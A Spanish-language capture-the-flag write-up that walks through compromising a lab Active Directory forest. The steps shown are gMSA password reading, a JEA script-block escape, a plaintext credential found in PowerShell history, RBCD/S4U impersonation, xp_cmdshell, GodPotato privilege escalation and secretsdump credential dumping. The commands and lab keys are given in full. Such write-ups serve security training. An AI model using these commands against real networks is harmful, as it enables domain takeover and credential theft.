Ahora que llego a DC2 puedo salir de dudas con el perfil de `Pong_gMSA$` que había en DC1, y para eso está el `--gmsa` de `netexec`, que lista estas cuentas, intenta leerles la contraseña con mi usuario y dice quién está autorizado a hacerlo. Ponerse a romper esa contraseña es perder el tiempo porque es aleatoria, pero el directorio se la entrega tan tranquilo a quien la cuenta tenga apuntado en `PrincipalsAllowedToReadPassword`.

```bash
proxychains -q netexec ldap dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --gmsa
```

![](image-20261128-121836.png)

`pong.htb` tiene una gMSA y es `Pong_gMSA$`, supuesto cerrado. Con `c.roberts` no puedo leerla (el campo `NTLM` devuelve `<no read permissions>`), pero `PrincipalsAllowedToReadPassword` trae un nombre, `gMSA Managers`, y lo siguiente es mirar quién está en ese grupo.

```bash
proxychains -q netexec ldap dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --groups "gMSA Managers"
```

![](image-20261128-130002.png)

Otro grupo vacío, que en esta máquina deben de ir de oferta, y me toca mirar **quién manda sobre el grupo**.

### DC2: BloodHound (Alternativa)

Para eso, y para ponerles nombre de una vez a los SID `1104`, `1123` y `1124` que tenía pendientes, repito la recogida de BloodHound contra DC2 con `-d pong.htb` y `-f dc2.pong.htb`. Aquí se nota el `krb5.conf` de dos realms, porque `rusthound-ce` usa la librería del sistema y tiene que convertir mi ticket de `PING.HTB` en uno para `ldap/dc2.pong.htb`. Dejo `proxychains` sin el `-q` para ver por dónde pasa.

```bash
KRB5CCNAME=c.roberts.ccache proxychains rusthound-ce -d pong.htb -f dc2.pong.htb -u C.Roberts -p AssumedBreach123 -k --zip
```

![](image-20261128-122647.png)

En la traza se ven los dos saltos de Kerberos, primero el `88` de DC1 y luego el de DC2, y `rusthound-ce` termina con su `Connected to PONG.HTB Active Directory!` y la recogida por LDAP completa. Por el camino suelta un `KDC error 68` (`KDC_ERR_WRONG_REALM`), que es del módulo que lee las GPO por SMB y solo se lleva por delante esa parte.

Importo el zip y voy directo a `gMSA Managers`. En "Inbound Object Control", entre las cuentas y grupos administrativos de `pong.htb` que cabría esperar, aparece un invitado, `IT@PING.HTB`, con una relación **Owns** y sus ocho miembros colgando, `c.roberts` incluido. Resulta que el grupo `IT` de mi dominio, ese que en `ping.htb` no pintaba nada, es el **propietario** de `gMSA Managers`, y el propietario de un objeto puede cambiarle los permisos aunque no tenga ningún otro derecho sobre él.

![](image-20261128-123553.png)

O sea, que `c.roberts` está en `IT`, `IT` es dueño de `gMSA Managers` y los miembros de `gMSA Managers` leen la contraseña de `Pong_gMSA$`.

El nodo de `Pong_gMSA$` trae además como descripción `JEA Enabled gMSA on DC1`, que me confirma lo del endpoint de JEA. Su SID acaba en `1123`, uno de los tres que tenía sin nombre, y el `1104` es `gMSA Managers`.

![](image-20261128-124036.png)

Igual que hice en DC1, contrasto con el `get writable` de `bloodyAD`, ahora contra el directorio de `pong.htb`.

```bash
KRB5CCNAME=c.roberts.ccache proxychains bloodyAD --host DC2.pong.htb -d pong.htb -k get writable
```

![](image-20261128-123623.png)

Salen los tres de siempre con los nombres de este dominio (mi cuenta no aparece porque `c.roberts` aquí no existe) y un cuarto, `gMSA Managers` con `DACL: WRITE`, que es justo el permiso que da ser el propietario. En la traza de `proxychains` solo sale el `389` de DC2 y no el `88`, porque `bloodyAD` ha encontrado en el ccache el ticket de `ldap/dc2.pong.htb` que dejó `rusthound-ce` y lo ha reaprovechado.

## Shell como Pong_gMSA$ en DC1

### Pertenencia a gMSA Managers

Para leer la contraseña tengo que estar dentro de `gMSA Managers`, y siendo el dueño debería bastar con añadirme y a correr. Pues tampoco, porque la ficha del grupo en BloodHound dice que su "Group Scope" es **Global**, y un grupo global solo admite miembros de su propio dominio.

![](image-20261128-124945.png)

Lo confirmo en el propio objeto, pidiéndole a `bloodyAD` el atributo `groupType`.

```bash
KRB5CCNAME=c.roberts.ccache proxychains -q bloodyAD --host DC2.pong.htb -d pong.htb -k get object "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" --attr groupType
```

![](image-20261128-125043.png)

Devuelve `-2147483646`, que en hexadecimal es `0x80000002`. Según la [definición del atributo](https://learn.microsoft.com/en-us/windows/win32/adschema/a-grouptype), el `0x80000000` lo marca como grupo de seguridad y el `0x00000002` como global.

Tirando de documentación, Microsoft define tres [ámbitos de grupo](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2003/cc755692%28v=ws.10%29), y de cada uno depende qué miembros admite, dónde se le pueden dar permisos y a qué se puede convertir.

| **Ámbito** | **Puede contener como miembros** | **Se pueden otorgar permisos** | **Se puede convertir en** | **Valor del tipo de grupo** |
|---|---|---|---|---|
| Global (el actual de `gMSA Managers`) | Cuentas y grupos globales del mismo dominio únicamente | Cualquier dominio en el bosque | Universal (si no es miembro de otro grupo global) | 0x00000002 |
| Local de dominio | Cuentas, grupos globales y universales de cualquier dominio (y grupos locales del mismo dominio). | Solo el mismo dominio | Universal (si no tiene ningún grupo local de dominio como miembro) | 0x00000004 |
| Universal | Cuentas, grupos globales y universales de cualquier dominio en el bosque | Cualquier dominio o bosque | Global (si no hay miembros de grupo universales) o local de dominio (sin restricciones) | 0x00000008 |

Según la tabla, el único ámbito que acepta cuentas de otro bosque es el **local de dominio**, porque el universal se queda en su propio bosque y `ping.htb` está en otro. Y para rematar, de global a local de dominio no se puede pasar directamente y hay que hacerlo con escala, primero a universal y de ahí a local de dominio.

Antes de eso me faltan permisos, porque como propietario lo único que puedo tocar es la DACL. Pues la toco, y con `add genericAll` me doy **control total** sobre el grupo. Mi cuenta la indico por su SID, porque en `pong.htb` `c.roberts` no existe como objeto.

```bash
KRB5CCNAME=c.roberts.ccache proxychains -q bloodyAD --host DC2.pong.htb -d pong.htb -k add genericAll "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" S-1-5-21-750635624-2058721901-1932338391-2617
```

![](image-20261128-181545.png)

Ahora ya puedo escribir el `groupType` con `set object`. El valor va en `-v` como entero de 32 bits con signo, que es una forma comodísima de trabajar. El bit de grupo de seguridad (`0x80000000`) vale `-2147483648`, con lo que universal (`0x80000008`) es `-2147483640` y local de dominio (`0x80000004`) es `-2147483644`.

```shell
# De global a universal
KRB5CCNAME=c.roberts.ccache proxychains -q bloodyAD --host DC2.pong.htb -d pong.htb -k set object "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" groupType -v -2147483640

# De universal a local de dominio
KRB5CCNAME=c.roberts.ccache proxychains -q bloodyAD --host DC2.pong.htb -d pong.htb -k set object "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" groupType -v -2147483644
```

![](image-20261128-181613.png)

Los dos cambios entran sin rechistar, y con el grupo ya convertido en local de dominio me añado como miembro con `add groupMember`, otra vez por SID.

```bash
KRB5CCNAME=c.roberts.ccache proxychains -q bloodyAD --host DC2.pong.htb -d pong.htb -k add groupMember "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" S-1-5-21-750635624-2058721901-1932338391-2617
```

![](image-20261128-181700.png)

El SID de `c.roberts` aparece ya entre los miembros de `gMSA Managers`.

### Lectura de la contraseña de Pong_gMSA$

Si repito ahora el `--gmsa` me va a seguir diciendo que nanai. Los grupos van dentro del [PAC](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/166d8064-c863-41e1-9c23-edaaa5f36962) del ticket y se calculan al emitirlo, y el que tengo en `c.roberts.ccache` es de antes de meterme en el grupo. Pido un TGT nuevo, que pisa el fichero, y repito la consulta con `--use-kcache` para que `netexec` use la identidad del ccache que hay en `KRB5CCNAME`.

```bash
impacket-getTGT ping.htb/c.roberts:AssumedBreach123
KRB5CCNAME=c.roberts.ccache proxychains -q netexec ldap pong.htb --use-kcache --gmsa
```

Y ahora sí me entrega las credenciales de `Pong_gMSA$`: el hash NT y las dos claves Kerberos, `aes128-cts-hmac-sha1-96` y `aes256-cts-hmac-sha1-96`, que `netexec` calcula a partir de la contraseña que ha leído del directorio.

{{< nota >}}
**NOTA**: Las versiones antiguas de `netexec` solo muestran el hash NT de la gMSA, sin las claves AES. Si es tu caso, se soluciona instalando la versión actual del repositorio.

```shell
pipx install --force git+https://github.com/Pennyw0rth/NetExec
```
{{< /nota >}}

### Acceso al endpoint de JEA

Para autenticarme como la gMSA tiro de su **clave AES256**, que `impacket-getTGT` acepta en `-aesKey` en lugar de la contraseña. La petición va por `proxychains` porque el KDC de `PONG.HTB` es DC2 y solo llego a él por el túnel.

```bash
proxychains impacket-getTGT -aesKey 725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6 'pong.htb/Pong_gMSA$'
```

![](image-20261128-184559.png)

El ticket queda en `Pong_gMSA$.ccache`, y antes de hacer nada con él lo pruebo contra el SMB de DC2.

```bash
KRB5CCNAME='pong_gMSA$.ccache' proxychains -q netexec smb dc2.pong.htb --use-kcache
```

![](image-20261128-183856.png)

`netexec` me autentica como `PONG.HTB\pong_gMSA$`, así que la clave es buena.

Con la gMSA en el bolsillo voy a por el endpoint de JEA. Entre la descripción de la cuenta (`JEA Enabled gMSA on DC1`) y el `JEA.pssc` sé que se llama `restricted` y que está en DC1. `evil-winrm-py`, la versión en Python de `evil-winrm`, admite en `-c` el nombre de la configuración de sesión a la que conectarse en lugar de `Microsoft.PowerShell`, que es [el endpoint de PowerShell remoto por defecto](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/register-jea). El `proxychains` sigue haciendo falta aunque vaya contra DC1, porque el ticket es de `PONG.HTB` y el cliente tiene que pasar por el KDC de DC2 para sacar el inter-realm hacia `PING.HTB`.

```bash
KRB5CCNAME='Pong_gMSA$.ccache' proxychains -q evil-winrm-py -i dc1.ping.htb -k -c restricted
```

![](image-20261128-185330.png)

Entro como `Pong_gMSA$@PONG.HTB` en la configuración `restricted`, y el cliente detecta el modo `ConstrainedLanguage`. Pruebo un simple `whoami` y ni eso me deja, porque la sesión solo expone los comandos que su configuración declara visibles y `whoami.exe` no está en la lista.

{{< nota >}}
**NOTA**: La línea `JEA mode (ConstrainedLanguage)` la imprime la versión de la rama principal del repositorio de `evil-winrm-py`, aunque el banner siga mostrando `v1.7.0`. La 1.7.0 publicada envía la entrada como invocaciones de cmdlets, sin soporte para script blocks. La de la rama principal detecta el modo de lenguaje del endpoint y, cuando este lo permite, envía la entrada como script.

```shell
uv tool install --force "evil-winrm-py[kerberos] @ git+https://github.com/adityatelange/evil-winrm-py"
```
{{< /nota >}}

### Escape de JEA

Un endpoint de JEA se configura por dos lados: qué comandos ve el usuario y qué [**modo de lenguaje**](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_language_modes) tiene la sesión, que decide cuánto PowerShell se puede escribir en ella. Las sesiones `RestrictedRemoteServer` [funcionan por defecto en NoLanguage](https://learn.microsoft.com/powershell/scripting/security/remoting/jea/session-configurations), que solo deja lanzar comandos, sin scripts ni variables, pero al `JEA.pssc` de este endpoint alguien le puso `ConstrainedLanguage`, que admite el lenguaje entero y solo limita los tipos de .NET.

Compruebo el modo desde dentro, listo los comandos que tengo y pruebo otra vez el `whoami`, pero esta vez metido en un script block que invoco con el operador `&`.

```powershell
$ExecutionContext.SessionState.LanguageMode
Get-Command
&{ whoami }
```

![](image-20261128-185659.png)

El modo es `ConstrainedLanguage` y `Get-Command` solo lista los ocho comandos que trae `RestrictedRemoteServer`, pero **el comando de dentro del script block se ejecuta** y devuelve `pong\pong_gmsa$`. El caso es que la visibilidad de los comandos solo se aplica a [lo que llega desde fuera del runspace](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.sessionstateentryvisibility), que es lo que yo le mando directamente a la sesión, y lo que va dentro del script block ya se ejecuta desde dentro. Todo el *Just Enough Administration* se queda en ponerle un `&{ }` delante a cada comando, así que tengo ejecución en DC1 como `Pong_gMSA$`.

## Shell como c.carlssen en DC2

### Perfil de Pong_gMSA$

El perfil de `Pong_gMSA$`, que antes solo podía mirar desde la puerta, ahora lo puedo leer. Lo recorro con un `tree /f`, y el `Out-String` es para que la sesión me devuelva la salida como texto.

```powershell
&{ tree 'C:\Users\Pong_gMSA$' /f | Out-String }
```

![](image-20261129-091828.png)

Lo único que hay son dos ficheros en `Documents`, `ITAccess.psrc` y `JEAconfig_backup.pssc`.

```powershell
&{ Get-Content 'C:\Users\Pong_gMSA$\Documents\JEAconfig_backup.pssc' | Out-String }
```

![](image-20261129-091841.png)

`JEAconfig_backup.pssc` es otra configuración de sesión, distinta de la de `C:\ProgramData`. Como autor figura `Pong\C.Carlssen`, y en `RoleDefinitions` esa misma cuenta recibe el rol `ITAccess`.

```powershell
&{ Get-Content 'C:\Users\Pong_gMSA$\Documents\ITAccess.psrc' | Out-String }
```

![](image-20261129-091905.png)

`ITAccess.psrc` es el [fichero de capacidades de rol](https://learn.microsoft.com/powershell/scripting/security/remoting/jea/role-capabilities) al que apunta esa definición, con los cmdlets, alias y programas que ve quien tenga el rol. Credenciales no hay en ninguno de los dos, pero me llevo un nombre nuevo de `pong.htb`, `c.carlssen`.

### Historial de PowerShell

Me queda por mirar el historial de PowerShell, que [PSReadLine guarda por usuario](https://learn.microsoft.com/en-us/powershell/module/psreadline/about/about_psreadline) en un fichero de texto de su perfil y que es de esos sitios donde siempre hay que mirar.

```powershell
&{ Get-Content 'C:\Users\Pong_gMSA$\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt' | Out-String }
```

![](image-20261129-092021.png)

```shell
ls
ls -force
hostname
whoami
whoami /all
Get-ExecutionPolicy
Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
Get-Help Get-Process
Get-Process
Get-Process | Sort-Object CPU -Descending
Get-Service
Get-Service | Where-Object Status -eq "Running"
Get-Service | Where-Object StartType -eq "Automatic"
gci
gci C:\
Getchilditem \Windows
Set-Location C:\Users\
ls
cd.\Public
ls
cd C:\
gic -Recurse -ErrorAction SilentlyContinue
gci -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Filter *.log
Get-ChildItem -Recurse -Include *.txt
Clear-Host
Get-Command
Get-Command *service*
Get-Command *process*
Get-CimInstance Win32_OperatingSystem
Get-CimInstance Win32_ComputerSystem
Get-CimInstance Win32_Process
Get-CimInstance Win32_LogicalDisk
Get-CimInstance Win32_BIOS
Get-Alias
Get-History
ipconfig
ipconfig /all
ping google.com
netstat -ano
Test-NetConnection google.com
Test-NetConnection google.com -Port 443
Get-DnsClientServerAddress
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8
tasklist
tasklist /v
ls
ls -force
Get-Process explorer
Get-EventLog -LogName System -Newest 20
Get-EventLog -LogName Application -Newest 20
Get-WinEvent -LogName Security -MaxEvents 10
Clear-EventLog -LogName Application
$env:Path
Get-PSDrive
Get-PSProvider
Get-
Get-Module -ListAvailable
Import-Module ActiveDirectory
Get-ADDomain
Get-ADUser -Filter *
Get-ADUser -Identity Administrator
Get-ADGroup -Filter * -Server pong.htb
Getadgroup
Get-adgroup "remote management users" -server pong.htb
$c = New-object System.management.automation.pscredential("pong\c.carlssen,$(convertto-securestring -asplaintext -force "A()DUJ!@414"))
Enter-pssession -computername dc2.pong.htb -credential $c
Get-ADComputer -Filter *
Get-ADUser -Filter * | Select-Object Name
Get-ADUser -Filter * | Export-Csv users.csv -NoTypeInformation
Import-Csv users.csv
gc -raw users.csv
cd C:\Temp
Copy-Item users.csv backup_users.csv
Move-Item backup_users.csv archive_users.csv
rm -f *.csv
Get-ScheduledTask
Get-ScheduledTask | Where-Object State -eq "Ready"
Restart-Service spooler
Stop-Service spooler
Start-Service spooler
Set-Service spooler -StartupType Automatic
Get-Service spooler
Get-Process powershell
Get-Process pwsh
$PSVersionTable
Get-Host
Clear-History
Get-History
Measure-Command { Get-Process }
ForEach ($i in 1..10) { Write-Output $i }
1..10 | ForEach-Object { $_ * 2 }
1..10 | Where-Object { $_ -gt 5 }
$numbers = 1..100
$numbers | Measure-Object -Sum
$numbers | Measure-Object -Average
$numbers | Sort-Object -Descending
$numbers | Select-Object -First 10
Get-ChildItem HKLM:\Software
Get-ChildItem HKCU:\Software
Get-Command -Module Microsoft.PowerShell.Management
Save-Help -DestinationPath C:\Help
Get-PSReadLineOption
Set-PSReadLineOption -PredictionSource History
Clear-Host
iwr -useb https://github.com/fleschutz/PowerShell/blob/main/scripts/play-mission-impossible.ps1

Exit
```

El historial es una fantasía, porque entre comandos de administración, un `ping google.com` desde un controlador de dominio y la descarga de un script que se llama `play-mission-impossible.ps1`, hay dos líneas seguidas que montan un `PSCredential` para `pong\c.carlssen` con **la contraseña en claro**, `A()DUJ!@414`, y lo usan en un `Enter-PSSession` contra `dc2.pong.htb`. Más abajo hay hasta un `Clear-History`, que limpia el historial de la sesión y deja este fichero tal cual. Justo antes de la credencial hay una consulta al grupo `Remote Management Users` de `pong.htb`, así que lo normal es que `c.carlssen` entre por WinRM en DC2.

### Acceso por WinRM a DC2

Pido su TGT con esa contraseña, también por `proxychains`.

```bash
proxychains impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414'
```

![](image-20261129-092344.png)

El KDC de `PONG.HTB` me lo da, o sea que la contraseña del historial sigue vigente y nadie la ha cambiado, y lo valido contra SMB.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q netexec smb dc2.pong.htb --use-kcache
```

![](image-20261129-092357.png)

Funciona, y abro la sesión de WinRM contra DC2 con `evil-winrm-py`, esta vez sobre el endpoint normal y sin inventos.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q evil-winrm-py -i dc2.pong.htb -k
```

![](image-20261129-092423.png)

Y ya estoy en DC2 como `pong\c.carlssen`.

## Enumeración local de DC2

Con DC2 hasta ahora solo había hablado por SMB y LDAP a través del túnel, sin un triste escaneo de puertos, y ya desde dentro listo lo que tiene en escucha con `netstat -ano`, filtrado por `LISTENING`.

```powershell
netstat -ano | findstr LISTEN
```

![](image-20261129-093116.png)

Entre los puertos habituales de un DC aparece el `1433`, el de **Microsoft SQL Server**, escuchando en todas las interfaces, porque instalar un SQL Server en un controlador de dominio siempre es buena idea.

## Ejecución de comandos como svc_sql en DC2

### Cuenta de servicio de MSSQL

Borro el ccache de `c.carlssen` y pido un TGT nuevo antes de consultar el directorio.

```bash
rm c.carlssen.ccache
proxychains impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414'
```

![](image-20261129-093332.png)

Para que un cliente se autentique por Kerberos contra SQL Server, el servicio tiene que tener un SPN registrado [en la cuenta con la que corre](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/register-a-service-principal-name-for-kerberos-connections), y eso me chiva quién está detrás. Busco en `pong.htb` las cuentas con un SPN `MSSQLSvc` con el `get search` de `bloodyAD`, que recibe el filtro LDAP en `--filter` y los atributos que quiero en `--attr`.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q bloodyAD -k --host dc2.pong.htb -d pong.htb get search --filter '(servicePrincipalName=MSSQLSvc*)' --attr sAMAccountName,servicePrincipalName
```

![](image-20261129-093350.png)

El SPN `mssqlsvc/dc2.pong.htb` cuelga de `svc_sql`, una cuenta de la OU `Service Accounts`, o sea que el SQL Server de DC2 corre con esa cuenta de dominio. Y ya que estoy, miro con `get writable` sobre qué puede escribir `c.carlssen`.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q bloodyAD -k --host dc2.pong.htb -d pong.htb get writable
```

![](image-20261129-093452.png)

Aparte de lo habitual, `c.carlssen` puede escribir sobre **tres cuentas de servicio**, `svc_sql`, `svc_print` y `svc_ldap`, y la primera, qué casualidad, es la del servidor SQL.

### Acceso a MSSQL como c.carlssen

Antes de abusar de eso quiero saber qué pinta `c.carlssen` dentro del servidor. El caso es que `impacket-mssqlclient` monta el SPN con el puerto (`MSSQLSvc/dc2.pong.htb:1433`) y el que está registrado va sin él, así que pido el ticket de servicio por separado con `impacket-getST` y le doy el SPN exacto en `-spn`.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q impacket-getST -k -no-pass -spn 'mssqlsvc/dc2.pong.htb' pong.htb/c.carlssen
```

![](image-20261129-093931.png)

El ticket se guarda en su propio ccache, `c.carlssen@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache`, y `impacket-mssqlclient` lo acepta aunque el SPN vaya sin puerto, porque al buscar en el ccache compara el nombre del host. El `-windows-auth` es para que use la autenticación integrada de Windows en lugar de la propia de SQL Server.

```bash
KRB5CCNAME='c.carlssen@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache' proxychains -q impacket-mssqlclient -no-pass -k -windows-auth dc2.pong.htb
```

![](image-20261129-093944.png)

Entro en un Microsoft SQL Server 2022 como `pong\C.Carlssen`, pero con el usuario `guest` en `master`, que es lo que te toca cuando no tienes usuario propio en la base de datos. Miro si por lo menos soy `sysadmin` y qué logins hay.

```sql
SELECT IS_SRVROLEMEMBER('sysadmin');
enum_logins
```

![](image-20261129-094131.png)

`IS_SRVROLEMEMBER('sysadmin')` devuelve un `0` bien redondo, y en la lista solo están `sa` y el grupo `BUILTIN\Users`, que será por donde entro. Así no hago nada en el servidor, de modo que busco **quién lo administra** tirando de grupos del directorio que lleven `sql` o `database` en el nombre.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q bloodyAD -k --host dc2.pong.htb -d pong.htb get search --filter '(&(objectClass=group)(|(cn=*sql*)(cn=*database*)))' --attr cn,member
```

![](image-20261129-094238.png)

Salen dos, uno que crea la propia instalación de SQL Server (`SQLServer2005SQLBrowserUser$DC2`, en un SQL Server 2022, cosas de Microsoft) y un **Database Admins** con dos miembros, `C.Adam` y `P.Reiner`, que por el nombre tiene toda la pinta de ser el que manda en el servidor.

### RBCD sobre svc_sql

Poder escribir sobre `svc_sql` me deja configurarle una **RBCD** (*Resource-Based Constrained Delegation*), una forma de [delegación de Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview) en la que es el propio recurso el que dice qué cuentas pueden presentarse ante sus servicios en nombre de otros usuarios. Esa lista está en el [atributo](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-allowedtoactonbehalfofotheridentity) `msDS-AllowedToActOnBehalfOfOtherIdentity` de la cuenta del servicio, y quien esté en ella puede usar las extensiones [S4U](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/1fb9caca-449f-4183-8f7a-1a5fc7e7290a) para pedirse un ticket a nombre de quien le dé la gana (**S4U2self**) y cambiarlo por otro para el servicio de destino (**S4U2proxy**).

El atributo lo escribe `bloodyAD add rbcd`, con la cuenta del servicio primero (`svc_sql`) y después la que va a poder delegar, que tiene que ser una de la que yo tenga la clave. `Pong_gMSA$` me viene de perlas, que para algo le saqué las claves.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q bloodyAD -k --host dc2.pong.htb -d pong.htb add rbcd svc_sql 'Pong_gMSA$'
```

![](image-20261129-094353.png)

El atributo estaba vacío y `bloodyAD` le crea el descriptor de seguridad. Desde este momento `Pong_gMSA$` puede hacerse pasar por cualquier usuario ante lo que corra con `svc_sql`.

### Suplantación de p.reiner

De los dos de `Database Admins` me quedo con `p.reiner`. `impacket-getST` hace los dos pasos de S4U si le paso en `-impersonate` a quién suplantar, así que me autentico con el ccache de la gMSA y pido el ticket para el SPN del SQL a su nombre.

```bash
ls *.ccache
KRB5CCNAME='Pong_gMSA$.ccache' proxychains -q impacket-getST -k -no-pass 'pong.htb/Pong_gMSA$' -impersonate p.reiner -spn mssqlsvc/dc2.pong.htb
```

![](image-20261129-094426.png)

Se ven las dos peticiones, `S4U2self` y `S4U2Proxy`, y el ticket queda en `p.reiner@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache`. Vuelvo a entrar al servidor con él y repito la consulta del rol.

```bash
KRB5CCNAME='p.reiner@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache' proxychains -q impacket-mssqlclient -no-pass -k -windows-auth dc2.pong.htb

SELECT IS_SRVROLEMEMBER('sysadmin');
```

![](image-20261129-094504.png)

Ahora el prompt dice `pong\P.Reiner` con el usuario `dbo` en `master`, y `IS_SRVROLEMEMBER('sysadmin')` devuelve `1`. La cuenta **es administradora del SQL Server**, como apuntaba `Database Admins`.

### xp_cmdshell

Y siendo `sysadmin` ya se sabe lo que toca, [xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql), el procedimiento almacenado que le pasa una cadena al intérprete de comandos de Windows y devuelve la salida. Viene deshabilitado, pero `mssqlclient` trae un `enable_xp_cmdshell` que lo activa con `sp_configure`.

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

![](image-20261129-094910.png)

La primera llamada falla porque todavía estaba apagado. Después del `enable_xp_cmdshell`, el `whoami` devuelve `pong\svc_sql`, la cuenta con la que corre el servicio y con la que se va a ejecutar todo lo que lance desde aquí. Ya tengo **ejecución de comandos en DC2**, y lo siguiente es mirarle los privilegios a esa cuenta.

```sql
xp_cmdshell "whoami /priv"
```

![](image-20261129-095020.png)

Entre los que tiene habilitados está **SeImpersonatePrivilege**.

## Compromiso de pong.htb

### SeImpersonatePrivilege

`SeImpersonatePrivilege` [permite a un programa suplantar a un cliente](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/impersonate-a-client-after-authentication) que se le ha conectado y actuar con su identidad, y Windows se lo da por defecto a los administradores y a las cuentas de servicio. El abuso es un clásico, consigues que se te conecte alguien con más privilegios que tú y te quedas con su token, que es lo que automatizan las herramientas de la familia **Potato**. Tiro de [GodPotato](https://github.com/BeichenDream/GodPotato), que según su documentación se aprovecha de un fallo de `rpcss` al tratar DCOM para sacar un token de `NT AUTHORITY\SYSTEM`.

Lo descargo en mi equipo y lo subo al `C:\ProgramData` de DC2 por la sesión de WinRM de `c.carlssen`. Como quien lo va a ejecutar es `svc_sql`, le doy lectura y ejecución a `Everyone` con `icacls` y me quito de problemas.

```bash
wget https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe
```

```powershell
cd C:\ProgramData
upload GodPotato-NET4.exe gp.exe
icacls .\gp.exe /grant Everyone:RX
```

![](image-20261129-095947.png)

Desde la sesión de SQL lo lanzo con `xp_cmdshell`, pasándole en `-cmd` lo que quiero que ejecute con el token que consiga.

```sql
xp_cmdshell C:\ProgramData\gp.exe -cmd "whoami"
```

![](image-20261129-100052.png)

GodPotato consigue su token de `NT AUTHORITY\SYSTEM`, arranca el proceso con él y el `whoami` devuelve `nt authority\system`.

### Administrador en DC2

Siendo `SYSTEM` en el DC, lo más cómodo es meter a `c.carlssen` en `Administrators`, que en un controlador de dominio es el grupo integrado del dominio y [da acceso sin restricciones a los controladores y al dominio](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups). Así sigo trabajando con una cuenta de la que tengo contraseña y sesión, en vez de ir lanzando cada cosa a través de la patata.

```sql
xp_cmdshell C:\ProgramData\gp.exe -cmd "net localgroup administrators c.carlssen /add"
```

![](image-20261129-100138.png)

El comando termina bien, pero pasa lo mismo que con la gMSA, que los tickets que tengo de `c.carlssen` son de antes y no llevan el grupo nuevo. Pido otro TGT y lo pruebo contra SMB.

```bash
proxychains impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414'
KRB5CCNAME=c.carlssen.ccache proxychains -q netexec smb dc2.pong.htb --use-kcache
```

![](image-20261129-100211.png)

`netexec` ya le planta el `(Pwn3d!)`, que es su forma de decir que la cuenta es administradora del host.

### Volcado de credenciales

Con un administrador en DC2 toca vaciarle los bolsillos con `impacket-secretsdump`, autenticado con el ticket (`-k -no-pass`), y guardo la salida con `tee` porque la voy a necesitar.

```bash
KRB5CCNAME=c.carlssen.ccache proxychains -q impacket-secretsdump -k -no-pass dc2.pong.htb | tee secretsdump_pong.txt
```

![](image-20261129-100604.png)

Primero saca los secretos locales, la SAM y los secretos de LSA, y después las credenciales de todo el dominio por **DRSUAPI**, el [protocolo de replicación](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/f977faaa-673e-4f66-b9bf-48c640241d47) entre controladores. Entre los secretos de LSA sale `_SC_MSSQLSERVER`, la entrada donde Windows guarda la contraseña de la cuenta con la que arranca el SQL Server, con la de `svc_sql` en claro, ahora que ya no me hace falta.

`pong.htb` ya es mío, pero la máquina se llama PingPong y me falta volver a `ping.htb`. Para eso tenía pendiente desde el principio la cuenta externa de `CA Managers`, la del SID acabado en `1124`, que resulta ser **R.Martinelli**. Con un `grep` saco sus líneas del volcado junto a las de `Administrator`.

```shell
grep -i 'administrator\|martinelli' secretsdump_pong.txt
```

![](image-20261129-100641.png)

Ahí están su hash NT y sus claves Kerberos, entre ellas la `aes256-cts-hmac-sha1-96`.

## Shell como Administrator en DC1

### Autenticación como r.martinelli

Con la AES256 de `r.martinelli` hago lo mismo que con la gMSA y pido su TGT.

```bash
proxychains impacket-getTGT pong.htb/r.martinelli -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
```

![](image-20261129-100657.png)

El ticket queda en `r.martinelli.ccache`, y lo pruebo contra el SMB de DC1 sin el `-q` para ver el recorrido de Kerberos.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains netexec smb dc1.ping.htb --use-kcache
```

![](image-20261129-100737.png)

Es el mismo salto entre realms que hacía `c.roberts`, pero al revés, primero el `88` de `PONG.HTB` y después el de `PING.HTB`, y `netexec` me autentica en DC1 como `PONG.HTB\r.martinelli`.

